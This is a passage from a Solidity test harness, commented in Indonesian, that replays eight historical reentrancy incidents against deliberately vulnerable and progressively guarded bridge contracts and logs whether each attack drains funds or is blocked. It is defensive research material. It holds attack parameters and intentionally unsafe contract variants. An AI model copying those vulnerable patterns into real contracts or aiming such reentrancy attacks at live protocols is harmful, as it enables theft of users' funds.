        returns (address payable bridge, PeerVault peer)
    {
        LockHub hub; // hanya terisi pada varian 4/5
        if (v == 0) {
            bridge = payable(address(new UnoptimizedBridge()));
        } else if (v == 1) {
            bridge = payable(address(new BridgeStaticOnly()));
        } else if (v == 2) {
            MonitorMock monitor = new MonitorMock();
            bridge = payable(address(new VictimBridge(address(monitor))));
            monitor.registerRecorder(bridge);
        } else if (v == 3) {
            bridge = payable(address(new LightweightBridge()));
        } else {
            // Varian guard 4 (SharedLockBridge) / 5 (ViewGuardedBridge):
            // kunci TSTORE BERSAMA lewat LockHub — bridge dan peer sama-sama
            // anggota hub, sehingga kunci menyeberang kontrak (penutup baris
            // 06/07; varian 5 menambah view-guard untuk baris 08 — BAB 6.4.2).
            hub = new LockHub();
            if (v == 4) {
                bridge = payable(address(new SharedLockBridge(address(hub))));
            } else {
                bridge = payable(address(new ViewGuardedBridge(address(hub))));
            }
        }

        peer = new PeerVault();
        peer.setBridge(bridge, v);
        if (address(hub) != address(0)) {
            hub.addMember(bridge);
            peer.setHub(address(hub));
            hub.addMember(address(peer));
        }
    }

    /// @dev Likuiditas korban: 10 ETH (2 pengguna x 5 ETH).
    function _fundBridge(address payable bridge) internal {
        vm.deal(u1, 100 ether);
        vm.deal(u2, 100 ether);
        _depositAs(u1, bridge, 5 ether);
        _depositAs(u2, bridge, 5 ether);
    }

    function _depositAs(address who, address payable b, uint256 val) internal {
        vm.prank(who);
        (bool ok, ) = b.call{value: val}(abi.encodeWithSignature("deposit()"));
        assertTrue(ok, "setup deposit korban gagal");
    }

    function _paramsFor(uint8 inc, uint8 v) internal pure returns (AttackParams memory p) {
        p.amt = uint96(1 ether);
        if (inc == 1) {
            // The DAO: bubble gaya asli + drain pasca-underflow (baseline)
            p.mode = M_SINGLE;
            p.depth = 5;
            p.bubble = (v == 0);
            p.drain = true;
            p.modal = 1 ether;
        } else if (inc == 2) {
            // Cream: swallow loop + drain
            p.mode = M_SINGLE;
            p.depth = 8;
            p.drain = true;
            p.modal = 1 ether;
        } else if (inc == 3) {
            p.mode = M_DEPOSIT_RE;
            p.depth = 1;
            p.modal = 1.1 ether;
        } else if (inc == 4) {
            p.mode = M_SWAP_RE;
            p.depth = 1;
            p.modal = 1.01 ether;
        } else if (inc == 5) {
            p.mode = M_SPRAY;
            p.depth = 1;
            p.modal = 1.11 ether;
        } else if (inc == 6) {
            p.mode = M_PEER_WD;
            p.depth = 3;
            p.modal = 2 ether;
        } else if (inc == 7) {
            p.mode = M_PEER_HOOK;
            p.depth = 2;
            p.modal = 2.1 ether;
        } else {
            p.mode = M_OBSERVE;
            p.depth = 0;
            p.modal = 2 ether;
        }
    }

    /// @dev Saldo penyerang pada bridge SETELAH serangan (kunci sudah lepas).
    function _fresh(uint8 v, address payable b, address who) internal view returns (uint256) {
        if (v == 0) {
            return UnoptimizedBridge(b).balances(who);
        } else if (v == 1) {
            (, uint96 bal) = BridgeStaticOnly(b).userBalances(who);
            return bal;
        } else if (v == 2) {
            (, uint96 bal) = VictimBridge(b).userBalances(who);
            return bal;
        } else if (v == 3) {
            (, uint96 bal) = LightweightBridge(b).userBalances(who);
            return bal;
        } else if (v == 4) {
            (, uint96 bal) = SharedLockBridge(b).userBalances(who);
            return bal;
        } else {
            return ViewGuardedBridge(b).balanceOf(who);
        }
    }

    function _logHeader(string memory name, string memory kelas) internal {
        console.log("");
        console.log(string.concat("=== INSIDEN ", name, " [", kelas, "] ==="));
        console.log("tier | status (gas panggilan serangan di kanan)");
    }

    function _logRow(uint8 inc, uint8 v, R memory r) internal {
        console.log(string.concat(_vName(v), " | ", _status(inc, r)), r.gasUsed);
    }

    function _incName(uint8 inc) internal pure returns (string memory) {
        if (inc == 1) return "01 TheDAO2016";
        if (inc == 2) return "02 CreamFinance2021";
        if (inc == 3) return "03 GrimFinance2021";
        if (inc == 4) return "04 Akropolis2020";
        if (inc == 5) return "05 Sentiment2023";
        if (inc == 6) return "06 Lendfme2020";
        if (inc == 7) return "07 OrbitBridge2023";
        return "08 CurveVyper2023";
    }

    function _vName(uint8 v) internal pure returns (string memory) {
        if (v == 0) return "Tier A Baseline";
        if (v == 1) return "Tier B CEI";
        if (v == 2) return "Tier C EWS-monitor";
        if (v == 3) return "Tier D TSTORE-inline";
        if (v == 4) return "Varian 4 SharedLock";
        return "Varian 5 ViewGuard";
    }

    function _status(uint8 inc, R memory r) internal pure returns (string memory) {
        if (inc == 1 || inc == 2) {
            return r.profit > 0 ? "DRAIN (serangan berhasil)" : "DIBLOKIR";
        }
        if (inc == 3) {
            return r.depOk ? "reentry deposit LOLOS (benign, kerugian 0)" : "DIBLOKIR";
        }
        if (inc == 4) {
            return r.swapOk ? "reentry swap LOLOS (tanpa kunci kontrak)" : "reentry swap DIBLOKIR";
        }
        if (inc == 5) {
            return r.swapOk ? "deposit+swap LOLOS" : "deposit LOLOS / swap DIBLOKIR";
        }
        if (inc == 6 || inc == 7) {
            return r.peerDrained > 0 ? "peer DIKURAS (lintas kontrak lolos)" : "peer AMAN";
        }
        if (!r.observeOk) return "observasi GAGAL";
        return r.observed > r.fresh
            ? "nilai BASI teramati (read-only lolos)"
            : "nilai segar (CEI, tanpa jendela basi)";
    }
}
